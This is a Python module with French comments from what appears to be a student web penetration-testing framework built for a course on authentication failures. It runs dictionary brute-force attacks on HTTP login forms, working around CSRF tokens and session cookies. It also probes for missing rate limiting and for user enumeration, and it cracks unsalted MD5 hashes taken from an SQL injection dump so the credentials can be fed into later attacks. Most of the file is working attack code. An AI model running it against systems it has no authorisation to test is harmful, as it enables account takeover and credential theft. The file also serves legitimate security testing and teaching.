"""
Brute force / attaque par dictionnaire contre un formulaire de login HTTP.
SANS hydra : on envoie nous-mêmes les requêtes HTTP POST.

Principe (cours Lecture 4, « Authentication Failures ») :
  On a une liste de mots de passe (wordlist). Pour chaque, on envoie une
  requête POST au formulaire de login. On décide du succès en comparant la
  réponse à celle d'un échec connu (code HTTP, redirection, cookie de
  session, marqueur d'erreur).

Ce module détecte aussi les faiblesses qui RENDENT le brute force possible,
et c'est ça que le cours valorise :
  - absence de rate limiting / verrouillage de compte (CWE-307)
  - énumération d'utilisateurs : message ou temps de réponse différent entre
    « utilisateur inconnu » et « mauvais mot de passe » (CWE-204)
  - absence de jeton CSRF sur le login
Il gère correctement les cookies de session et les jetons CSRF (comme un vrai
navigateur), sinon la cible moderne rejette toutes les tentatives.

Enchaînement : le formulaire de login est trouvé automatiquement par le
crawler ; les identifiants trouvés sont déposés dans le contexte pour que
auth_chain attaque ensuite la zone protégée. Si injection_scanner a extrait
un dump MD5, on tente aussi de le casser (hors ligne) avec la wordlist.
"""

import hashlib
import re
import time

from core.context import get_context
from core.http import HttpClient
from core.module_base import AttackModule
from core.taxonomy import vuln, info
from core.webtest import refresh_csrf, CSRF_NAMES

FAIL_WORDS = re.compile(r"incorrect|invalid|wrong|fail|erreur|refus|unknown|inconnu|denied|bad", re.I)
SUCCESS_WORDS = re.compile(r"dashboard|logout|déconnexion|bienvenue|welcome|admin|profil|mon compte", re.I)


class BruteForce(AttackModule):
    name = "brute_force"
    description = "Brute force / dictionnaire sur login HTTP + détection rate limiting, énumération, cassage de hash (sans hydra)"
    order = 50
    category = "Authentification"
    options_schema = [
        {"name": "username", "label": "Utilisateur ciblé", "type": "text", "default": "admin"},
        {"name": "wordlist", "label": "Wordlist", "type": "text", "default": "wordlists/common_passwords.txt"},
        {"name": "max_attempts", "label": "Tentatives max", "type": "number", "default": 200},
        {"name": "usernames", "label": "Utilisateurs à tester (séparés par ,)", "type": "text", "default": "admin,alice,user,root,test"},
    ]

    def run(self, target, options):
        ctx = get_context(options, target)
        client = HttpClient(timeout=float(options.get("timeout", 6)))
        bases = ctx.get_web_bases(options, client)
        if not bases:
            return [info("Aucune application web : brute force sans objet")]

        passwords = self._load(options.get("wordlist", "wordlists/common_passwords.txt"))
        findings = []
        for base in bases:
            form = self._find_login(ctx, client, base)
            if not form:
                findings.append(info(f"Aucun formulaire de login trouvé sur {base}"))
            else:
                findings += self._attack_form(ctx, client, base, form, passwords, options)
        findings += self._crack_hashes(ctx, passwords)
        return findings

    def _load(self, path):
        try:
            with open(path, encoding="utf-8", errors="ignore") as f:
                return [l.strip() for l in f if l.strip()]
        except FileNotFoundError:
            return ["admin", "password", "123456", "admin123", "root", "toor", "guest", "letmein"]

    def _find_login(self, ctx, client, base):
        """Repère le formulaire qui a un champ mot de passe (via le crawler)."""
        for f in ctx.get_sitemap(base, client).forms:
            if any(i["type"] == "password" for i in f["inputs"]):
                usr = next((i["name"] for i in f["inputs"]
                            if i["type"] in ("text", "email") or "user" in i["name"].lower()
                            or "mail" in i["name"].lower() or "login" in i["name"].lower()), None)
                pwd = next((i["name"] for i in f["inputs"] if i["type"] == "password"), None)
                if usr and pwd:
                    return {"url": f["url"], "page": f["page"], "method": f["method"],
                            "user_field": usr, "pass_field": pwd, "inputs": f["inputs"]}
        return None

    def _submit(self, client, form, username, password):
        data = {i["name"]: i["value"] for i in form["inputs"]
                if i["type"] not in ("submit", "button", "image")}
        data[form["user_field"]] = username
        data[form["pass_field"]] = password
        data = refresh_csrf(client, form["page"], data)
        data[form["user_field"]] = username
        data[form["pass_field"]] = password
        t = time.perf_counter()
        r = client.post(form["url"], data=data, follow_redirects=False)
        r_elapsed = time.perf_counter() - t
        return r, r_elapsed

    @staticmethod
    def _set_session(r):
        """Un cookie de SESSION a-t-il été posé (hors cookie CSRF) ?"""
        for raw in r.header_all("set-cookie"):
            name = raw.split("=", 1)[0].strip().lower()
            if CSRF_NAMES.search(name):
                continue
            if "session" in name or "sess" in name or "auth" in name or "token" in name:
                return raw.split("=", 1)[1].split(";")[0] if "=" in raw else "1"
        return None

    def _is_success(self, r, fail_ref):
        """
        Succès = la réponse DIFFÈRE de l'échec de référence. On compare toujours
        à fail_ref pour éviter les faux positifs : beaucoup d'applications posent
        un cookie de session et/ou redirigent même quand le login échoue.
        """
        # 1) redirection : succès si la destination diffère de celle de l'échec
        if r.status in (301, 302, 303) and r.header("location"):
            if fail_ref.status not in (301, 302, 303):
                return not FAIL_WORDS.search(r.text)
            return r.header("location") != fail_ref.header("location")
        # 2) cookie de session posé seulement en cas de succès (pas sur l'échec)
        sess, fail_sess = self._set_session(r), self._set_session(fail_ref)
        if sess and sess != fail_sess and fail_sess is None:
            return True
        # 3) code HTTP distinct de l'échec
        if r.status == 200 and fail_ref.status not in (200, 0) and not FAIL_WORDS.search(r.text):
            return True
        # 4) marqueur de succès présent ici et absent de l'échec
        if not FAIL_WORDS.search(r.text) and SUCCESS_WORDS.search(r.text) \
                and not SUCCESS_WORDS.search(fail_ref.text):
            return True
        return False

    def _attack_form(self, ctx, client, base, form, passwords, options):
        out = []
        loc = f"{form['method'].upper()} {form['url']}"
        has_csrf = any(CSRF_NAMES.search(i["name"]) for i in form["inputs"])

        # Référence d'échec (utilisateur + mot de passe bidons)
        fail_ref, _ = self._submit(client.clone(), form, "aas_nobody_xyz", "aas_wrong_xyz")

        # --- énumération d'utilisateurs ---
        out += self._user_enum(client, form, fail_ref, options)

        # --- rate limiting : 15 essais rapides, voit-on un blocage ? ---
        blocked_at = None
        t0 = time.time()
        for i in range(15):
            r, _ = self._submit(client.clone(), form, "aas_probe", f"wrong{i}")
            if r.status == 429 or re.search(r"too many|rate limit|locked|verrou|bloqu|captcha|try again later", r.text, re.I):
                blocked_at = i + 1
                break
        rate = 15 / max(time.time() - t0, 0.01)
        if blocked_at:
            out.append(info("Protection contre le brute force détectée",
                            f"Blocage après {blocked_at} tentatives sur {loc}.",
                            "Bon point : le rate limiting / verrouillage fonctionne."))
        else:
            out.append(vuln("no_rate_limit", "Absence de limitation des tentatives de connexion",
                            description=f"15 tentatives de connexion échouées ont été acceptées d'affilée "
                                        f"(~{rate:.0f} req/s) sans blocage, CAPTCHA ni verrouillage : le brute "
                                        "force et le credential stuffing sont possibles.",
                            evidence=f"Formulaire : {loc}\nAucun code 429 ni message de blocage.", url=base))

        if not has_csrf:
            out.append(vuln("no_csrf_login", "Formulaire de connexion sans jeton anti-CSRF",
                            description="Aucun champ anti-CSRF : facilite le login CSRF et l'automatisation des attaques.",
                            evidence=f"Champs : {[i['name'] for i in form['inputs']]}", url=base))

        # --- attaque par dictionnaire proprement dite ---
        users = [u.strip() for u in options.get("usernames", options.get("username", "admin")).split(",") if u.strip()]
        max_attempts = int(options.get("max_attempts", 200))
        found = []
        for username in users:
            c = client.clone()
            for i, pwd in enumerate(passwords[:max_attempts]):
                r, _ = self._submit(c, form, username, pwd)
                if self._is_success(r, fail_ref):
                    found.append((username, pwd, i + 1))
                    ctx.add_credentials(form["url"], username, pwd, c.cookies)
                    ctx.log(f"identifiants trouvés : {username}:{pwd}", "warning")
                    break
        for username, pwd, tries in found:
            out.append(vuln("weak_credentials", f"Identifiants faibles trouvés : {username}:{pwd}",
                            description=f"Le compte « {username} » utilise un mot de passe présent dans la wordlist, "
                                        f"trouvé en {tries} tentative(s). Combiné à l'absence de rate limiting, "
                                        "la compromission du compte est triviale.",
                            evidence=f"{username} : {pwd}  (tentative n°{tries})\nFormulaire : {loc}",
                            url=base, parameter=form["user_field"]))
        if not found:
            out.append(info("Brute force sans succès",
                            f"{len(users)} utilisateur(s) × {min(len(passwords), max_attempts)} mots de passe testés.",
                            "Résultat attendu si la politique de mot de passe est robuste."))
        return out

    def _user_enum(self, client, form, fail_ref, options):
        """Compare « utilisateur inconnu » et « bon user / mauvais mot de passe »."""
        likely = [u.strip() for u in options.get("usernames", "admin,alice,user,root,test").split(",")][:5]

        def signature(text):
            # normalise : HTML retiré, et on isole la phrase qui contient le
            # marqueur d'échec (« login failed: unknown user » vs
            # « ...incorrect password »), ailleurs que dans le menu/nav.
            t = re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", text)).strip().lower()
            m = re.search(r"[^.?!]*\b(fail|incorrect|invalid|unknown|inconnu|wrong|refus|denied|erreur)\b[^.?!]*", t)
            return m.group(0).strip() if m else t[:120]

        samples = {}
        for u in ["aas_definitely_not_a_user_12345"] + likely:
            r, _ = self._submit(client.clone(), form, u, "aas_wrong_pw_xyz")
            sig = (r.status, signature(r.text).replace(u.lower(), "<user>"))
            samples.setdefault(sig, []).append(u)
        if len(samples) > 1:
            detail = "\n".join(f"- réponse {st} / « {msg} » : {', '.join(us)}"
                               for (st, msg), us in samples.items())
            return [vuln("user_enumeration", "Énumération d'utilisateurs possible",
                         description="L'application répond différemment selon que le compte existe ou non : "
                                     "un attaquant peut dresser la liste des comptes valides avant le brute force.",
                         evidence=detail, url=form["url"], parameter=form["user_field"])]
        return []

    def _crack_hashes(self, ctx, passwords):
        """Cassage hors ligne des hash MD5 extraits par SQLi (john/hashcat maison)."""
        dump = ctx.data.get("md5_dump")
        if not dump:
            return []
        rainbow = {hashlib.md5(p.encode()).hexdigest(): p for p in passwords}
        cracked = []
        for pair in re.split(r"\s*;\s*", dump):
            m = re.match(r"(.+?):([0-9a-fA-F]{32})$", pair.strip())
            if m and m.group(2).lower() in rainbow:
                cracked.append((m.group(1), rainbow[m.group(2).lower()], m.group(2)))
        if cracked:
            for user, pwd, h in cracked:
                ctx.add_credentials(ctx.data.get("login_url", ""), user, pwd)
            return [vuln("weak_hash", f"Hash MD5 cassés hors ligne : {len(cracked)} mot(s) de passe retrouvé(s)",
                         description="Les hash extraits par injection SQL sont du MD5 non salé. En recalculant "
                                     "le MD5 de chaque mot de passe de la wordlist (table arc-en-ciel maison), "
                                     "on retrouve les mots de passe en clair instantanément.",
                         evidence="\n".join(f"{u} : {h} -> {p}" for u, p, h in cracked))]
        return []
